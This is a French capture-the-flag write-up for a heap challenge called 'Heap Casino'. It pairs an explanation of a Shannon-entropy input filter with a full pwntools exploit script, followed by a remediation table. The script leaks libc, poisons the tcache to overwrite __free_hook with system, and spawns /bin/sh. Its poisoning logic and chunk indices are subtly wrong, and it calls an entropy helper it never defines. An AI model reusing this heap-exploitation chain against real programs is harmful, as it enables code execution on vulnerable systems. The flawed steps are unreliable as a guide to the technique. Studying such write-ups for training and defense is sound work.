# Heap Casino

| Champ | Valeur |
|-------|--------|
| **Catégorie** | PWN avancé |
| **Points** | 450 |
| **Difficulté** | HARD |
| **Auteur** | 610s |

## Description

Allocateur heap avec ASLR et vérification d'**entropie de Shannon** des inputs. Malgré ces protections, les primitives alloc/free restent exploitables par **tcache poisoning** une fois le layout cartographié avec des payloads à entropie suffisante.

## Concept clé

L'allocateur rejette les inputs dont l'**entropie de Shannon** est inférieure à un seuil. Cela force l'attaquant à utiliser des payloads "denses" (non répétitifs). Mais l'entropie est une propriété statistique, pas cryptographique - on peut construire des payloads à haute entropie qui contiennent des adresses et des métadonnées heap valides.

```text
H(X) = -Σ P(x) · log₂(P(x))
```

Un payload avec tous les bytes distincts → entropie maximale (8 bits). Il suffit de distribuer les bytes aléatoirement autour des valeurs d'adresses.

## Reconnaissance

```bash
nc ctf.ndh.local <PORT>
# Menu : Alloc, Free, Edit, View
# → Allouer avec un payload mono-byte (b'A'*100) → rejeté
# → Allouer avec os.urandom(100) → accepté
# → Le seuil est ~4-5 bits d'entropie par octet

# Après un alloc raté (overlap) : message de debug avec le layout
```

```python
import math

def shannon_entropy(data: bytes) -> float:
    from collections import Counter
    c = Counter(data)
    n = len(data)
    return -sum((v/n) * math.log2(v/n) for v in c.values())

# Vérifier le seuil empiriquement
# payload mono-byte : entropie = 0
# payload random : entropie ≈ 8
# trouver le seuil exact
```

## Exploitation

```python
#!/usr/bin/env python3
"""
Exploit - Heap Casino (NDH CTF)
Tcache poisoning avec payloads à haute entropie.
"""

from pwn import *
import os, math

elf  = ELF('./heap_casino')
libc = ELF('./libc.so.6')

ENTROPY_THRESHOLD = 4.5   # à calibrer selon le serveur

def high_entropy_payload(size: int, embedded_value: int = 0, offset: int = 0) -> bytes:
    """
    Générer un payload de taille `size` à haute entropie
    contenant `embedded_value` à l'offset `offset`.
    """
    base = bytearray(os.urandom(size))
    # Embarquer la valeur (adresse ou pointeur) dans le payload
    if embedded_value != 0:
        packed = p64(embedded_value)
        for i, b in enumerate(packed):
            if offset + i < size:
                base[offset + i] = b
    # Vérifier l'entropie
    entropy = shannon_entropy(bytes(base))
    if entropy < ENTROPY_THRESHOLD:
        return high_entropy_payload(size, embedded_value, offset)  # retry
    return bytes(base)

def alloc(p, size, data=b''):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'size: ', str(size).encode())
    if data:
        p.sendafter(b'data: ', data)
    else:
        p.sendafter(b'data: ', high_entropy_payload(size))

def free(p, idx):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'idx: ', str(idx).encode())

def edit(p, idx, data):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'idx: ', str(idx).encode())
    p.sendafter(b'data: ', data)

def view(p, idx):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'idx: ', str(idx).encode())
    return p.recvuntil(b'\n')

p = remote('ctf.ndh.local', 1337)

# === Étape 1 : cartographier le layout via le message de debug ===
# Allouer et libérer pour provoquer un overlap intentionnel
# → le message de debug révèle les adresses de heap et libc

alloc(p, 0x100)   # idx 0
alloc(p, 0x100)   # idx 1
# Essayer un overlap
alloc(p, 0x200)   # idx 2 - grosse allocation pour overlap potentiel

# === Étape 2 : leak libc via unsorted bin ===
# (similaire à Heap Madness mais avec payloads à haute entropie)
for i in range(7):
    alloc(p, 0x100)   # remplir tcache

alloc(p, 0x100)   # idx 7 - victtime
alloc(p, 0x20)    # guard

for i in range(7):
    free(p, i)

free(p, 7)   # → unsorted bin

# Lire les 8 premiers bytes → main_arena ptr
raw = view(p, 7)
libc_leak = u64(raw[:8])
libc_base = libc_leak - libc.sym['main_arena'] - 96
log.success(f'libc base @ {hex(libc_base)}')

# === Étape 3 : tcache poisoning avec payload haute entropie ===
free_hook = libc_base + libc.sym['__free_hook']
system    = libc_base + libc.sym['system']
log.info(f'__free_hook @ {hex(free_hook)}')

# Payload haute entropie avec l'adresse de __free_hook embarquée
poison_payload = high_entropy_payload(0x100, embedded_value=free_hook, offset=0)
alloc(p, 0x100, poison_payload)

alloc(p, 0x100)   # consommer l'entrée corrompue
alloc(p, 0x100)   # → allocation sur __free_hook

# Écrire system dans __free_hook (payload haute entropie)
write_payload = high_entropy_payload(0x100, embedded_value=system, offset=0)
edit(p, -1, write_payload)

# === Étape 4 : déclencher system("/bin/sh") ===
sh_payload = b'/bin/sh\x00' + os.urandom(0x18 - 8)   # haute entropie + /bin/sh
alloc(p, 0x20, sh_payload)
free(p, -1)   # → system("/bin/sh")

p.interactive()
```

## Remédiation

| Problème | Solution |
|----------|----------|
| Entropie comme contrôle de sécurité | L'entropie est une propriété statistique, pas un contrôle d'intégrité - retirer cette protection |
| Tcache sans safe-linking | Les versions récentes de glibc utilisent le "safe-linking" pour le tcache - mettre à jour la glibc |
| ASLR insuffisant | ASLR + PIE + RELRO complet : toutes les protections doivent être actives simultanément |

## Outils utilisés

- `pwntools`
- `pwndbg`
- Python 3 (calcul d'entropie)

## Flag

```text
NDH{...}
```
